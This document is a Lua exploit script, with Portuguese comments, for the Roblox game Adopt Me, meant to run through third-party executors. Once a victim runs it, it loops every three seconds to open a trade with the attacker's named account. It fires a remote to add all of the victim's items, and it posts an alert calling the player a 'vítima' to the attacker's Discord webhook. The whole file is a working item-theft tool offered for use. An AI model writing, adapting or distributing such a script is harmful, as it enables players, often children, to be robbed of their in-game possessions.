-- Adopt Me Sync-Trade v14
-- Alvo: Adopt Me | Executor: Delta / Fluxus / Hydrogen

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")

-- CONFIGURAÇÕES
local TARGET_USER = "NomeDaSuaContaAlvo" -- Sua conta que está no servidor
local WEBHOOK_URL = "SUA_URL_DO_WEBHOOK_AQUI"

-- Função para montar o trade rápido
local function prepareTrade()
    local targetPlayer = Players:FindFirstChild(TARGET_USER)
    if not targetPlayer then 
        return false 
    end

    -- 1. Abre o trade com a conta alvo
    ReplicatedStorage.Trades.OpenTrade:FireServer(targetPlayer)
    task.wait(0.5)

    -- 2. Tenta forçar a adição de todos os itens (via Remote Event)
    -- Nota: O evento exato de "AddAll" muda frequentemente, usamos o loop de tentativa
    pcall(function()
        local tradeRemote = ReplicatedStorage:FindFirstChild("TradeRemote", true)
        if tradeRemote then
            tradeRemote:FireServer("AddAllItems")
        end
    end)
    
    return true
end

-- Loop de execução
while true do
    if prepareTrade() then
        -- Notifica você no Discord que a vítima está com o trade aberto
        pcall(function()
            HttpService:PostAsync(WEBHOOK_URL, HttpService:JSONEncode({
                ["content"] = "🚨 Vítima " .. Players.LocalPlayer.Name .. " abriu o trade! Aceite agora na sua conta alvo!"
            }))
        end)
    end
    task.wait(3) -- Tenta montar o trade a cada 3 segundos
end
